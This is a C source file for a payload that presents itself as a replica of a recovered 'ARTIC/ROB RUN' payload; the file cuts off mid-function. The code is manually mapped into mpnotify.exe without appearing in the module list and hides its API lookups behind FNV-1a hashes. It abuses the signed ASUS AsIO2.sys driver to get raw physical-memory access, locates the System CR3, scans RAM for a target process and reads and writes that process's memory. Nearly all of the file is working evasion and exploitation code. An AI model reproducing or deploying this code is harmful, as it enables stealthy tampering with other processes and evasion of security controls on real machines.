/*
 * payload_main.c — ARTIC/ROB RUN replica payload.
 *
 * Manually mapped into the sacrificial host (mpnotify.exe) at the preferred
 * base 0x180000000 by the loader. Not registered in the PEB module list
 * (pathless image, like the recovered ARTIC payload).
 *
 * Reproduces the observed ARTIC payload behavior:
 *   1. Named mutex "Local\IgniteRobRunPhysicalMap" — STATUS_OBJECT_NAME_
 *      COLLISION (183) treated as "already running" (cf. sub_1800551E8).
 *   2. Opens \??\Asusgio2 from inside mpnotify (the signed ASUS AsIO2.sys device).
 *   3. Bootstraps kernel state with ARTIC's low-stub [0, 0x90000) System-CR3
 *      discovery, validates PsInitialSystemProcess and System's DTB, then walks
 *      ActiveProcessLinks for the host (by pid) and target (by name), recording
 *      EPROCESS/base/CR3 like the recovered global record.
 *   4. Installs a 1:1 physical-memory identity window into its own page
 *      tables (randomized free PML4 slot and starting PDPT index, PML4E 0x17),
 *      then reads/writes physical memory with no IOCTL.
 *   5. Reads and writes the target's memory through the engine (CR3 walk +
 *      physical access) and reports everything in the params block.
 *
 * Build: static SDL2/MSVC runtime. ntdll is located through the host PEB and
 * its exports are resolved by FNV-1a name hash (ARTIC style).
 */
#include <stdint.h>
#include <intrin.h>
#include "../../src/common/engine_core.h"
#include "../../src/common/params.h"
#include "features_diag.h"

typedef unsigned long long u64;
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;
typedef long NTSTATUS;

/* ---- resolved ntdll APIs (dynamic, hash-based like ARTIC) ---- */
typedef struct { u16 len; u16 max; u32 pad; u64 buffer; } UNICODE_STRING64; /* 16 bytes */
typedef struct { u32 Length; u32 pad; u64 RootDirectory; u64 ObjectName;
                 u32 Attributes; u32 pad2; u64 SecurityDescriptor;
                 u64 SecurityQualityOfService; } OBJATTR64; /* 0x30 bytes */
typedef struct { u64 LowPart; long long HighPart; } BIGINT;

typedef void        (*fn_RtlInitUnicodeString)(void* dest, const u16* src);
typedef NTSTATUS    (*fn_NtCreateMutant)(u64* handle, u32 desired, void* attr, int owner);
typedef NTSTATUS    (*fn_NtOpenFile)(u64* handle, u32 access, void* attr, u32* iosb,
                                     u32 share, u32 opts);
typedef NTSTATUS    (*fn_NtDeviceIoControlFile)(u64 handle, void* event, void* apcRoutine,
                                                void* apcCtx, u32* iosb, u32 code,
                                                void* in, u32 inlen, void* out, u32 outlen);
typedef NTSTATUS    (*fn_NtReadFile)(u64 handle, void* event, void* apcRoutine,
                                     void* apcCtx, u64* iosb, void* buf, u32 len,
                                     BIGINT* offset, void* key);
typedef NTSTATUS    (*fn_NtQuerySystemInformation)(u32 info_class, void* info,
                                                   u32 info_len, u32* return_len);
typedef NTSTATUS    (*fn_NtClose)(u64 handle);

static fn_RtlInitUnicodeString  p_RtlInitUnicodeString;
static fn_NtCreateMutant        p_NtCreateMutant;
static fn_NtOpenFile            p_NtOpenFile;
static fn_NtDeviceIoControlFile p_NtDeviceIoControlFile;
static fn_NtReadFile            p_NtReadFile;
static fn_NtQuerySystemInformation p_NtQuerySystemInformation;
static fn_NtClose               p_NtClose;
typedef long        (*fn_RtlAddVectoredExceptionHandler)(u32 first, void* handler);
static fn_RtlAddVectoredExceptionHandler p_RtlAddVEH;
typedef NTSTATUS    (*fn_NtTerminateProcess)(u64 process, u32 code);
static fn_NtTerminateProcess p_NtTerminateProcess;
typedef u64         (*fn_RtlAddFunctionTable)(void* table, u32 count, u64 base);
static fn_RtlAddFunctionTable p_RtlAddFunctionTable;
extern char __ImageBase;

static u64 g_device;         /* \\.\Asusgio2 handle */
engine_ctx g_ctx;
engine_ops g_ops;
engine_cache g_cache;
u64 g_tgt_cr3;
u64 g_marker_va;
u32 g_marker_size;
u64 g_write_tick;
robrun_params* g_params;
static int g_gui_started;
static u64 g_mutex;          /* Local\IgniteRobRunPhysicalMap */
static u32 g_ioctl_pairs;    /* driver map/unmap pairs used */
static volatile robrun_params* g_prm;  /* live breadcrumb target */
static int g_target_bound;
static u32 g_target_watch_ms;
void feat_target_reset(void);

/* params block living in the dedicated .params section (loader fills it) */
#pragma section(".params", read, write)
__declspec(allocate(".params"))
volatile robrun_params g_params_block;

/* ---- inline helpers (no CRT) — rep movsb: correct for uncached views ---- */
static void* mem_set(void* d, int c, u64 n) {
    __stosb((unsigned char*)d, (unsigned char)c, n);
    return d;
}
static void* mem_copy(void* d, const void* s, u64 n) {
    __movsb((unsigned char*)d, (const unsigned char*)s, n);
    return d;
}
static int mem_cmp(const void* a, const void* b, u64 n) {
    const u8* x = (const u8*)a; const u8* y = (const u8*)b;
    while (n--) { if (*x != *y) return (int)*x - (int)*y; x++; y++; }
    return 0;
}

/* FNV-1a over the lowercase export name (ARTIC resolves APIs the same way) */
static u64 fnv1a_lower(const char* name) {
    u64 h = 0xCBF29CE484222325ull;
    while (*name) {
        char c = *name++;
        if (c >= 'A' && c <= 'Z') c += 32;
        h ^= (u8)c;
        h *= 0x100000001B3ull;
    }
    return h;
}

/* ---- PEB walk: locate ntdll ---- */
typedef struct { u64 Flink; u64 Blink; } LE64;

typedef struct _LDR_ENTRY_MIN {
    LE64 InLoadOrderLinks;
    LE64 InMemoryOrderLinks;
    LE64 InInitializationOrderLinks;
    u64  DllBase;
    u64  EntryPoint;
    u32  SizeOfImage;
    u32  pad0;
    u16  FullLen; u16 FullMax; u32 pad1; u64 FullBuffer;
    u16  BaseLen; u16 BaseMax;  u32 pad2; u64 BaseBuffer;
} LDR_ENTRY_MIN;

static u64 find_ntdll_base(void) {
    /* PEB address supplied by the loader (ProcessBasicInformation) — avoids
       any gs-base assumptions for threads created in a suspended process. */
    u64 peb = g_prm ? g_prm->host_peb : 0;
    if (!peb)
        return 0;
    u64 ldr = *(u64*)(peb + 0x18);
    LE64* head = (LE64*)(ldr + 0x10); /* PEB_LDR_DATA.InLoadOrderModuleList */
    LE64* cur = (LE64*)head->Flink;
    for (int i = 0; i < 24 && cur != head; i++) {
        LDR_ENTRY_MIN* e = (LDR_ENTRY_MIN*)cur;
        const u16* name = (const u16*)e->BaseBuffer;
        u64 len = e->BaseLen / 2;
        if (name && len >= 9) {           /* "ntdll.dll" = 9 chars */
            const u16* p = name + (len - 9);
            if ((p[0] | 0x20) == 'n' && (p[1] | 0x20) == 't' &&
                (p[2] | 0x20) == 'd' && (p[3] | 0x20) == 'l' &&
                (p[4] | 0x20) == 'l' && (p[5] | 0x20) == '.' &&
                (p[6] | 0x20) == 'd' && (p[7] | 0x20) == 'l' &&
                (p[8] | 0x20) == 'l')
                return e->DllBase;
        }
        cur = (LE64*)cur->Flink;
    }
    return 0;
}

/* Export table walk with FNV-1a(lower(name)) matching.
   Forwarded exports (entry RVA inside the export directory, e.g.
   user32!DefWindowProcW -> "NTDLL.NtdllDefWindowProc_W") are followed in
   the named module — their entry points at a string, not at code. */
static u64 find_module(const char* lowername);   /* defined in gui.c */
static u64 pe_export_by_hash_d(u64 image_base, u64 hash, int depth);
static u64 pe_export_by_hash(u64 image_base, u64 hash) {
    return pe_export_by_hash_d(image_base, hash, 0);
}
static u64 pe_export_by_hash_d(u64 image_base, u64 hash, int depth) {
    u8* base = (u8*)image_base;
    if (depth > 8) return 0;
    if (base[0] != 'M' || base[1] != 'Z') return 0;
    u32 e_lfanew = *(u32*)(base + 0x3C);
    u8* nth = base + e_lfanew;
    if (*(u32*)nth != 0x00004550u) return 0;
    u8* opt = nth + 0x18;
    u32 export_rva = *(u32*)(opt + 0x70);
    u32 export_size = *(u32*)(opt + 0x74);
    if (!export_rva) return 0;
    u8* exp = base + export_rva;
    u32 names_count = *(u32*)(exp + 0x18);
    u32* names = (u32*)(base + *(u32*)(exp + 0x20));
    u16* ords  = (u16*)(base + *(u32*)(exp + 0x24));
    u32* funcs = (u32*)(base + *(u32*)(exp + 0x1C));
    for (u32 i = 0; i < names_count; i++) {
        const char* n = (const char*)(base + names[i]);
        if (fnv1a_lower(n) == hash) {
            u32 rva = funcs[ords[i]];
            if (export_size && rva >= export_rva &&
                rva < export_rva + export_size) {
                /* forwarder: "DLL.Function" or "api-ms-win-...!..." style */
                const char* fwd = (const char*)(base + rva);
                char dll[64];
                u64 di = 0;
                while (fwd[di] && fwd[di] != '.' && di < 60) {
                    char c = fwd[di];
                    if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
                    dll[di] = c;
                    di++;
                }
                if (!fwd[di]) return 0;
                dll[di] = 0;
                if (di < 56) {
                    dll[di] = '.'; dll[di + 1] = 'd';
                    dll[di + 2] = 'l'; dll[di + 3] = 'l'; dll[di + 4] = 0;
                }
                u64 mod = find_module(dll);
                if (!mod) {
                    /* forwarder target not loaded yet (e.g. gdi32 for
                       FillRect/CreateSolidBrush) — load it on demand */
                    typedef NTSTATUS (*fn_LdrLoadDll)(u16*, u32*, void*, u64*);
                    u64 nt = find_module("ntdll.dll");
                    fn_LdrLoadDll ld = nt ? (fn_LdrLoadDll)
                        pe_export_by_hash_d(nt, fnv1a_lower("LdrLoadDll"),
                                            depth + 1) : 0;
                    if (ld) {
                        struct { u16 len; u16 max; u32 pad; u64 buffer; } un;
                        u16 wname[64];
                        u64 n = 0;
                        while (dll[n] && n < 60) {
                            wname[n] = (u16)(u8)dll[n];
                            n++;
                        }
                        wname[n] = 0;
                        un.len = (u16)(n * 2);
                        un.max = (u16)((n + 1) * 2);
                        un.pad = 0;
                        un.buffer = (u64)wname;
                        u64 hbase = 0;
                        if (ld(0, 0, &un, &hbase) == 0)
                            mod = hbase;
                    }
                }
                if (!mod) return 0;
                return pe_export_by_hash_d(mod, fnv1a_lower(fwd + di + 1),
                                           depth + 1);
            }
            return image_base + rva;
        }
    }
    return 0;
}

static int native_read_at(u64 file, u64 offset, void* buf, u32 len) {
    BIGINT bo;
    bo.LowPart = (u32)offset;
    bo.HighPart = (long long)(offset >> 32);
    u64 iosb[2] = { 0, 0 };
    NTSTATUS st = p_NtReadFile(file, 0, 0, 0, iosb, buf, len, &bo, 0);
    return st >= 0 && iosb[1] == len;
}

static int module_entry_is_ntoskrnl(const u8* entry) {
    static const char want[] = "ntoskrnl.exe";
    u16 off = *(const u16*)(entry + 0x26);
    if (off >= 256)
        return 0;
    const char* name = (const char*)(entry + 0x28 + off);
    unsigned i = 0;
    for (; want[i]; i++) {
        if (off + i >= 256 || name[i] == 0)
            return 0;
        char c = name[i];
        if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
        if (c != want[i])
            return 0;
    }
    return name[i] == 0;
}

static int resolve_psi_rva_from_disk(u32* rva_out) {
    __declspec(align(64)) static u8 hdr[0x1000];
    __declspec(align(64)) static u8 exports[0x100000];
#define PSI_FAIL(code) do { if (g_prm) g_prm->out_pattern[61] = (code); goto done; } while (0)
    static const u16 path[] = L"\\??\\C:\\Windows\\System32\\ntoskrnl.exe";
    UNICODE_STRING64 un;
    un.pad = 0;
    p_RtlInitUnicodeString(&un, path);
    OBJATTR64 oa;
    mem_set(&oa, 0, sizeof(oa));
    oa.Length = 0x30;
    oa.Attributes = 0x40;
    oa.ObjectName = (u64)&un;
    u32 open_iosb[2] = { 0, 0 };
    u64 file = 0;
    NTSTATUS st = p_NtOpenFile(&file, 0x00120089u, &oa, open_iosb,
                               1, 0x60);
    if (st < 0 || file == 0) {
        if (g_prm) g_prm->out_pattern[61] = 1;
        return 0;
    }

    int ok = 0;
    if (!native_read_at(file, 0, hdr, sizeof(hdr)) || hdr[0] != 'M' ||
        hdr[1] != 'Z')
        PSI_FAIL(2);
    u32 e_lfanew = *(u32*)(hdr + 0x3C);
    if (e_lfanew + 0x108 > sizeof(hdr))
        PSI_FAIL(3);
    u8* nth = hdr + e_lfanew;
    if (*(u32*)nth != 0x00004550u || *(u16*)(nth + 0x18) != 0x20B)
        PSI_FAIL(4);

    u16 nsec = *(u16*)(nth + 6);
    u16 opt_size = *(u16*)(nth + 0x14);
    u8* opt = nth + 0x18;
    u8* sec = opt + opt_size;
    if (sec + (u64)nsec * 40 > hdr + sizeof(hdr))
        PSI_FAIL(5);
    u32 exp_rva = *(u32*)(opt + 0x70);
    u32 exp_size = *(u32*)(opt + 0x74);
    if (!exp_rva || exp_size < 23 || exp_size > sizeof(exports))
        PSI_FAIL(6);

    u64 exp_off = 0;
    for (u16 i = 0; i < nsec; i++, sec += 40) {
        u32 va = *(u32*)(sec + 12);
        u32 raw_size = *(u32*)(sec + 16);
        u32 raw = *(u32*)(sec + 20);
        u64 delta = (u64)exp_rva - va;
        if (exp_rva >= va && delta < raw_size &&
            delta + exp_size <= raw_size) {
            exp_off = (u64)raw + delta;
            break;
        }
    }
    if (!exp_off || !native_read_at(file, exp_off, exports, exp_size))
        PSI_FAIL(7);

    u32 num_funcs = *(u32*)(exports + 20);
    u32 num_names = *(u32*)(exports + 24);
    u32 funcs_rva = *(u32*)(exports + 28);
    u32 names_rva = *(u32*)(exports + 32);
    u32 ords_rva = *(u32*)(exports + 36);
    if (!num_funcs || !num_names || funcs_rva < exp_rva ||
        names_rva < exp_rva || ords_rva < exp_rva)
        PSI_FAIL(8);
    u32 funcs_off = funcs_rva - exp_rva;
    u32 names_off = names_rva - exp_rva;
    u32 ords_off = ords_rva - exp_rva;
    if (funcs_off > exp_size || num_funcs > (exp_size - funcs_off) / 4 ||
        names_off > exp_size || num_names > (exp_size - names_off) / 4 ||
        ords_off > exp_size || num_names > (exp_size - ords_off) / 2)
        PSI_FAIL(9);

    static const char want[] = "PsInitialSystemProcess";
    for (u32 i = 0; i < num_names; i++) {
        u32 name_rva = *(u32*)(exports + names_off + 4 * i);
        if (name_rva < exp_rva || name_rva - exp_rva > exp_size - sizeof(want))
            continue;
        const char* name = (const char*)(exports + name_rva - exp_rva);
        if (mem_cmp(name, want, sizeof(want)) != 0)
            continue;
        u16 ord = *(u16*)(exports + ords_off + 2 * i);
        if (ord >= num_funcs)
            PSI_FAIL(10);
        u32 fn = *(u32*)(exports + funcs_off + 4 * ord);
        if (fn >= exp_rva && fn < exp_rva + exp_size)
            PSI_FAIL(11);
        *rva_out = fn;
        ok = 1;
        break;
    }

done:
    p_NtClose(file);
    if (!ok && g_prm && g_prm->out_pattern[61] == 0)
        g_prm->out_pattern[61] = 12;
#undef PSI_FAIL
    return ok;
}

static u64 resolve_kernel_base(void) {
    __declspec(align(64)) static u8 modules[0x100000];
    u32 needed = 0;
    p_NtQuerySystemInformation(0x0B, 0, 0, &needed);
    if (!needed || needed > sizeof(modules))
        return 0;
    NTSTATUS st = p_NtQuerySystemInformation(0x0B, modules, needed, &needed);
    if (st < 0 || needed > sizeof(modules) || needed < 0x20)
        return 0;
    u8* entry = modules + 8;
    u32 count = *(u32*)modules;
    for (u32 i = 0; i < count && entry + 296 <= modules + needed;
         i++, entry += 296) {
        if (!module_entry_is_ntoskrnl(entry))
            continue;
        u64 nt_base = *(u64*)(entry + 0x10);
        if ((nt_base & 0xFFF) == 0 && nt_base >= 0xFFFF800000000000ull)
            return nt_base;
    }
    return 0;
}

static int resolve_ntdata_payload(robrun_params* prm) {
    u64 nt_base = resolve_kernel_base();
    if (!nt_base)
        return 0;
    u32 psi_rva = 0;
    if (!resolve_psi_rva_from_disk(&psi_rva))
        return 0;
    prm->nt_base = nt_base;
    prm->psi_rva = psi_rva;
    return 1;
}

/* ---- engine ops backed by \\.\Asusgio2 ---- */
static int w32_map(void* user, u64 bytes, u64 phys,
                   u64* out_handle, u64* out_view, u64* out_object) {
    (void)user;
    /* ARTIC reuses one 40-byte buffer: size/phys set, rest zero for map */
    u64 req[5];
    req[0] = bytes; req[1] = phys; req[2] = 0; req[3] = 0; req[4] = 0;
    u32 iosb[2];
    u64 t0 = __rdtsc();
    NTSTATUS st = p_NtDeviceIoControlFile(g_device, 0, 0, 0, iosb,
                                          (u32)ASIO2_IOCTL_MAP,
                                          req, 40, req, 40);
    u64 t1 = __rdtsc();
    (void)t1;
    if (st < 0 || req[2] == 0 || req[3] == 0) {
        if (g_prm)
            g_prm->out_target_base = (u64)(u32)st;  /* last map failure status */
        return ENGINE_ERR_MAP;
    }
    *out_handle = req[2];
    *out_view   = req[3];
    *out_object = req[4];
    g_ioctl_pairs++;
    return ENGINE_OK;
}

static int w32_unmap(void* user, u64 handle, u64 view, u64 object) {
    (void)user;
    /* the unmap request carries the full previous buffer (observed) */
    u64 req[5];
    req[0] = 0; req[1] = 0;
    req[2] = handle; req[3] = view; req[4] = object;
    u32 iosb[2];
    (void)p_NtDeviceIoControlFile(g_device, 0, 0, 0, iosb,
                                  (u32)ASIO2_IOCTL_UNMAP,
                                  req, 40, req, 40);
    return ENGINE_OK;
}

static int w32_view_copy(void* user, u64 view_va, u64 view_offset,
                         void* buf, u64 len, int write) {
    (void)user;
    void* dst = (void*)(view_va + view_offset);
    if (write) mem_copy(dst, buf, len);
    else       mem_copy(buf, dst, len);
    return ENGINE_OK;
}

/* ---- CRC32 (read verification) ---- */
static u32 crc32_buf(const u8* p, u32 n) {
    u32 c = 0xFFFFFFFFu;
    for (u32 i = 0; i < n; i++) {
        c ^= p[i];
        for (int k = 0; k < 8; k++)
            c = (c >> 1) ^ (0xEDB88320u & (0u - (c & 1)));
    }
    return c ^ 0xFFFFFFFFu;
}

/* ---- kernel bootstrap (ARTIC workflow) ----
   1. scan the low stub [0, 0x90000) for the System CR3
   2. validate PsInitialSystemProcess and System's DirectoryTableBase
   3. walk ActiveProcessLinks for the host (pid) and target (name) */

static u64 g_sys_eproc;   /* System EPROCESS kernel VA */
static u64 g_ram_upper;
static u64 g_sys_cr3;     /* System DTB — translates all kernel VAs */

/* EPROCESS field offsets verified against the live 10.0.26200.9974 build:
   DTB +0x28, pid +0x1D0, ActiveProcessLinks +0x1D8, ImageBase +0x2B0,
   ImageFileName +0x338, Peb +0x2E0 (ARTIC resolver case 2 = 736). */
#define EPROC_DTB        0x28
#define EPROC_PID        0x1D0
#define EPROC_LINKS      0x1D8
#define EPROC_IMAGEBASE  0x2B0
#define EPROC_NAME       0x338
#define EPROC_USERDTB    0x158
#define EPROC_PEB        0x2E0
#define EPROC_HEAD       0x348   /* covers ImageFileName + 16 */

static u64 g_ram_bases[64], g_ram_sizes[64];
static int g_ram_count = 0;
static int phys_in_ram(u64 pa) {
    for (int i = 0; i < g_ram_count; i++)
        if (pa >= g_ram_bases[i] && pa < g_ram_bases[i] + g_ram_sizes[i])
            return 0 + 1;
    return 0;
}

static u32 g_walk_fail;   /* last walk failure point (level*10+reason) */

static int is_kernel_va(u64 v) {
    return (v >> 48) == 0xFFFFull;
}

/* plain walk for kernel VAs: kernel page tables live partly OUTSIDE the
   Mm-managed runs (the boot-time tables sit in firmware-reserved low RAM,
   e.g. the System DTB at phys 0x1AE000 on this box), so no range guard
   here — kernel-VA translations always resolve to real memory */
static int walk_validated(engine_ctx* ctx, engine_ops* ops, u64 cr3, u64 va,
                          u64* pa_out) {
    u64 table = cr3 & ROBRUN_PAGE_MASK;
    u64 entry;
    static const unsigned shifts[4] = { 39, 30, 21, 12 };
    for (int level = 0; level < 3; level++) {
        if (engine_phys_copy(ctx, ops, table + 8 * ((va >> shifts[level]) & 0x1FF),
                             &entry, 8, 0) != ENGINE_OK) {
            g_walk_fail = 10u * (u32)level + 1; return 0;
        }
        if ((entry & 1) == 0) { g_walk_fail = 10u * (u32)level + 2; return 0; }
        if (entry & 0x80) { /* large page: direct mapping */
            u64 low_mask = (level == 1) ? 0x3FFFFFFFull : 0x1FFFFFull;
            *pa_out = (entry & ROBRUN_PAGE_MASK) + (va & low_mask);
            return 1;
        }
        table = entry & ROBRUN_PAGE_MASK;
    }
    if (engine_phys_copy(ctx, ops, table + 8 * ((va >> 12) & 0x1FF),
                         &entry, 8, 0) != ENGINE_OK) {
        g_walk_fail = 41; return 0;
    }
    if ((entry & 1) == 0 && (entry & 0xC00ull) != 0x800ull) { g_walk_fail = 42; return 0; }
    *pa_out = (entry & ROBRUN_PAGE_MASK) + (va & 0xFFF);
    return 1;
}

static int is_user_va(u64 v) {
    return v >= 0x10000ull && v < 0x800000000000ull;
}

static int validate_target_image(engine_ctx* ctx, engine_ops* ops, u64 dtb,
                                 const u8* eproc, u64* base_out, u64* peb_out) {
    u64 base = 0, peb = 0, pa = 0;
    mem_copy(&peb, eproc + EPROC_PEB, 8);
    if (!is_user_va(peb) || (peb & 0xFFF) != 0)
        return 0;

    if (!walk_validated(ctx, ops, dtb, peb + 0x10, &pa) || pa == 0 ||
        engine_phys_copy(ctx, ops, pa, &base, 8, 0) != ENGINE_OK ||
        !is_user_va(base) || (base & 0xFFFF) != 0)
        return 0;

    u8 mz[2] = { 0, 0 };
    if (walk_validated(ctx, ops, dtb, base, &pa) && pa != 0 &&
        engine_phys_copy(ctx, ops, pa, mz, 2, 0) == ENGINE_OK) {
        if (mz[0] != 'M' || mz[1] != 'Z')
            return 0;
    }

    if (base_out) *base_out = base;
    if (peb_out) *peb_out = peb;
    return 1;
}

extern u32 g_off_dtb, g_off_pid, g_off_name;   /* set from the recovered offsets */

/* find the target EPROCESS by scanning physical RAM for its ImageFileName
   + pid (no process-list walk needed — session isolation immune). Returns
   the DirectoryTableBase, and the EPROCESS physical page via out_page. */
static u64 find_target_eprocess_direct(engine_ctx* ctx, engine_ops* ops,
                                       u64 nt_base, const wchar_t* wname,
                                       u32 tgt_pid, u64* out_eproc_phys,
                                       u64* out_base, u64* out_peb) {
    #define SCAN_SPAN 0x100000ull
    #define SCAN_MAX_RANGES 64
    __declspec(align(64)) static u8 span[SCAN_SPAN];
    u64 bases[SCAN_MAX_RANGES], sizes[SCAN_MAX_RANGES];
    int n = 0;
    static const struct { unsigned int base; unsigned int count; } mm_runs[9] = {
        { 0x130000u, 0x18000u },
        { 0x00009Fu, 0x000100u },
        { 0x0099FFu, 0x00A000u },
        { 0x00A210u, 0x00DF0u },
        { 0x00B021u, 0x60044u },
        { 0x785FFu,  0x019FAu },
        { 0x79FFCu,  0x00004u },
        { 0x100000u, 0x757000u },
        { 0x7CA3D0u, 0x000001u },
    };
    n = 9;
    for (int i = 0; i < n; i++) {
        bases[i] = (u64)mm_runs[i].base * 0x1000ull;
        sizes[i] = (u64)mm_runs[i].count * 0x1000ull;
    }
    if (g_ctx.range_count > 0) {          /* true per-boot Mm runs win */
        n = 0;
        for (unsigned i = 0; i < g_ctx.range_count && n < SCAN_MAX_RANGES; i++) {
            if (g_ctx.ranges[i].size == 0) continue;
            bases[n] = g_ctx.ranges[i].base;
            sizes[n] = g_ctx.ranges[i].size;
            n++;
        }
    }
    /* prefer the runtime-discovered Mm runs (per-boot): they exclude the
       GPU BAR apertures that hang the machine when read */
    if (g_ctx.range_count > 0) {
        n = 0;
        for (unsigned i = 0; i < g_ctx.range_count && n < SCAN_MAX_RANGES; i++) {
            if (g_ctx.ranges[i].size == 0) continue;
            bases[n] = g_ctx.ranges[i].base;
            sizes[n] = g_ctx.ranges[i].size;
            n++;
        }
    }

    char want[16];
    u64 want_len = 0;
    for (; wname[want_len] && want_len < 15; want_len++)
        want[want_len] = (char)wname[want_len];
    want[want_len] = 0;

    for (int pass = 0; pass < 2; pass++) {
        if (pass == 1) {
            u64 top = g_ram_upper;
            if (top > 0x1000000000ull) top = 0x1000000000ull;
            n = 1;
            bases[0] = 0x100000;
            sizes[0] = (top > 0x100000) ? (top - 0x100000) : 0;
        }
        for (int r = 0; r < n; r++) {
            u64 range_end = bases[r] + sizes[r];
            for (u64 pa = bases[r]; pa + 0x1000 <= range_end; ) {
                u64 cur = range_end - pa;
                if (cur > SCAN_SPAN) cur = SCAN_SPAN;
                if (engine_phys_copy(ctx, ops, pa, span, cur, 0) != ENGINE_OK) {
                    pa += cur;
                    continue;
                }
                for (u64 off = 0; off + EPROC_HEAD <= cur; off += 16) {
                    const u8* q = span + off;
                    int ok = 1;
                    for (u64 c = 0; c <= want_len; c++) {
                        char got = q[g_off_name + c];
                        char w = (c < want_len) ? want[c] : 0;
                        if (got != w) { ok = 0; break; }
                    }
                    if (!ok) continue;
                    if (tgt_pid && *(const u32*)(q + g_off_pid) != tgt_pid)
                        continue;
                    u64 dtb = *(const u64*)(q + g_off_dtb);
                    if (dtb == 0 || (dtb & 0xFFF) != 0 || (dtb >> 52) != 0)
                        continue;
                    dtb &= ROBRUN_PAGE_MASK;
                    /* liveness: the kernel-image entry must exist, and the
                       target's PEB and main image must resolve through this DTB */
                    u64 live = 0;
                    if (engine_phys_copy(ctx, ops, dtb + 0xFF8, &live, 8, 0)
                        != ENGINE_OK || live == 0)
                        continue;
                    u64 pa2 = 0;
                    if (!walk_validated(ctx, ops, dtb, nt_base, &pa2) || pa2 == 0)
                        continue;
                    u8 mz[2] = { 0, 0 };
                    if (engine_phys_copy(ctx, ops, pa2, mz, 2, 0) != ENGINE_OK ||
                        mz[0] != 'M' || mz[1] != 'Z')
                        continue;
                    u64 base = 0, peb = 0;
                    if (!validate_target_image(ctx, ops, dtb, q, &base, &peb))
                        continue;
                    if (out_eproc_phys) *out_eproc_phys = pa + off;
                    if (out_base) *out_base = base;
                    if (out_peb) *out_peb = peb;
                    return dtb;
                }
                pa += cur;
            }
        }
    }
    return 0;
    #undef SCAN_SPAN
    #undef SCAN_MAX_RANGES
}

/* translate + read a kernel VA through a CR3 using the engine walker */
static int read_kernel_va(engine_ctx* ctx, engine_ops* ops, u64 cr3,
                          u64 va, void* buf, u64 len) {
    u8* p = (u8*)buf;
    while (len) {
        u64 pa = 0;
        if (engine_walk(ctx, ops, cr3, va, &pa) != ENGINE_OK || pa == 0)
            return 0;
        u64 in_page = va & 0xFFF;
        u64 chunk = 0x1000 - in_page;
        if (chunk > len) chunk = len;
        if (engine_phys_copy(ctx, ops, pa, p, chunk, 0) != ENGINE_OK)
            return 0;
        p += chunk; va += chunk; len -= chunk;
    }
    return 1;
}

/* ---- runtime physical memory ranges ----------------------------------------
   The MmPhysicalMemoryBlock runs are per-boot (GPU ReBAR moves the
   apertures), so the dump-hardcoded table is only a hint. Once a kernel CR3
   is known, locate the MmPhysicalMemoryBlock pointer in ntoskrnl's data and
   validate its runs against the installed RAM size. */
static int discover_mm_runs(engine_ctx* ctx, engine_ops* ops, u64 nt_base,
                            u64 ram_upper, u64 out_bases[32], u64 out_sizes[32],
                            int* out_count) {
    static u8 img[0x400000];
    u8 hdr[0x1000];
    *out_count = 0;
    if (!read_kernel_va(ctx, ops, g_sys_cr3, nt_base, hdr, sizeof(hdr)))
        return 0;
    if (hdr[0] != 'M' || hdr[1] != 'Z')
        return 0;
    u32 e_lfanew = *(u32*)(hdr + 0x3C);
    if (e_lfanew + 0x108 > sizeof(hdr))
        return 0;
    u8* nth = hdr + e_lfanew;
    u32 size_image = *(u32*)(nth + 0x18 + 0x38);      /* OptionalHeader.SizeOfImage */
    u16 nsec = *(u16*)(nth + 6);
    u16 opt_size = *(u16*)(nth + 0x14);
    u8* opt = nth + 0x18;
    if (size_image == 0 || size_image > 0x2000000)
        return 0;
    /* .data section */
    u64 data_rva = 0, data_size = 0;
    for (u16 i = 0; i < nsec && i < 32; i++) {
        u8* sec = opt + opt_size + i * 40;
        if (sec + 40 > hdr + sizeof(hdr))
            break;
        char nm[9];
        mem_copy(nm, sec, 8);
        nm[8] = 0;
        if (nm[0] == '.' && nm[1] == 'd' && nm[2] == 'a') {
            data_rva = *(u32*)(sec + 12);
            data_size = *(u32*)(sec + 8);
            break;
        }
    }
    if (data_rva == 0 || data_size == 0 || data_size > sizeof(img))
        data_size = size_image < sizeof(img) ? size_image : sizeof(img);
    {
        u64 rva = data_rva ? data_rva : 0;
        u64 sz = data_size;
        if (rva + sz > size_image) sz = size_image - rva;
        if (sz > sizeof(img)) sz = sizeof(img);
        if (sz == 0)
            return 0;
        if (!read_kernel_va(ctx, ops, g_sys_cr3, nt_base + rva, img, sz))
            return 0;
    }
    u64 total_limit = ram_upper ? ram_upper / 0x1000 : 0;   /* pages */
    u64 want_pages = total_limit / 2;
    for (u64 off = 0; off + 8 <= data_size; off += 8) {
        u64 p = *(u64*)(img + off);
        if ((p >> 48) != 0xFFFFull)          /* kernel VA */
            continue;
        u8 blk[528];
        if (!read_kernel_va(ctx, ops, g_sys_cr3, p, blk, sizeof(blk)))
            continue;
        u32 cnt = *(u32*)blk;
        if (cnt == 0 || cnt > 32)
            continue;
        u64 prev_end = 0;
        u64 sum = 0;
        int ok = 1;
        for (u32 i = 0; i < cnt; i++) {
            u64 b = *(u64*)(blk + 16 + 16 * i);
            u64 c = *(u64*)(blk + 24 + 16 * i);
            if (c == 0 || b < prev_end || b >= 0x10000000ull || c > 0x10000000ull) {
                ok = 0;
                break;
            }
            prev_end = b + c;
            sum += c;
        }
        if (!ok || (total_limit && (sum > total_limit || sum < want_pages)))
            continue;
        int n = 0;
        for (u32 i = 0; i < cnt && n < 32; i++) {
            out_bases[n] = *(u64*)(blk + 16 + 16 * i) * 0x1000ull;
            out_sizes[n] = *(u64*)(blk + 24 + 16 * i) * 0x1000ull;
            n++;
        }
        *out_count = n;
        return 1;
    }
    return 0;
}

/* Read MmPhysicalMemoryBlock through the System CR3 found in the low stub
   (nt + psi_rva + 0xD8 on 26200/26300) and return the per-boot RAM runs. */
static int get_true_mm_runs(engine_ctx* ctx, engine_ops* ops, u64 nt_base,
                            u32 psi_rva, u64 ram_upper,
                            u64* bases, u64* sizes, int max_ranges) {
    u64 cr3 = g_sys_cr3;
    if (g_prm) g_prm->out_dbg[46] = (u8)(cr3 ? 1 : 0);
    if (!cr3) return 0;
    /* MmPhysicalMemoryBlock pointer: psi_rva + 0xD8 (26200 + 26300 verified) */
    u64 ptr = 0;
    if (!read_kernel_va(ctx, ops, cr3, nt_base + psi_rva + 0xD8, &ptr, 8))
        return 0;
    if (g_prm) g_prm->out_dbg[47] = (u8)((ptr >> 48) == 0xFFFF);
    if ((ptr >> 48) != 0xFFFF)
        return 0;
